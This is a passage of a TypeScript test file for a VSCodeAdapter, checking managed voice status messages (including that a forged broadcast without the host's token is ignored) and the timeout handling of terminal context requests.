    await vi.waitFor(() => expect(adapter.managedVoice!.status()).toEqual({ configured: false, voiceId: 'v1', notEntitled: false }));

    windowTarget.dispatchEvent(hostMessage({ type: 'voice:status', status: { configured: true, voiceId: 'v1', notEntitled: false } }));
    expect(adapter.managedVoice!.status()).toMatchObject({ configured: true });
    // A forged broadcast, without the host's token, changes nothing.
    windowTarget.dispatchEvent(hostMessage({ type: 'voice:status', status: { configured: false, voiceId: 'v1' } }, 'forged'));
    expect(adapter.managedVoice!.status()).toMatchObject({ configured: true });
  });
});

describe('VSCodeAdapter terminal context', () => {
  beforeEach(stubWebviewEnv);
  afterEach(() => { vi.unstubAllGlobals(); vi.useRealTimers(); });

  it('waits out the pty-host child\'s bound and takes the host\'s answer', async () => {
    vi.useFakeTimers();
    const adapter = new VSCodeAdapter();
    let settled: unknown;
    void adapter.terminalContext({ op: 'info', id: 'pane-1' }).then((info) => { settled = info; });
    const request = postMessage.mock.calls.at(-1)![0];
    expect(request.type).toBe('pty:context');
    await vi.advanceTimersByTimeAsync(TERMINAL_CONTEXT_CHILD_TIMEOUT_MS);
    expect(settled).toBeUndefined();
    windowTarget.dispatchEvent(hostMessage({ type: 'pty:contextResult', requestId: request.requestId, result: { cwd: '/repo' } }));
    await vi.advanceTimersByTimeAsync(0);
    expect(settled).toEqual({ cwd: '/repo' });
  });

  it('rejects with an error, not a TypeError, when the host never answers', async () => {
    vi.useFakeTimers();
    const adapter = new VSCodeAdapter();
    const answer = adapter.terminalContext({ op: 'info', id: 'pane-1' });
    const assertion = expect(answer).rejects.toThrow('The extension host did not answer');
    await vi.advanceTimersByTimeAsync(TERMINAL_CONTEXT_TIMEOUT_MS);
    await assertion;
  });
});
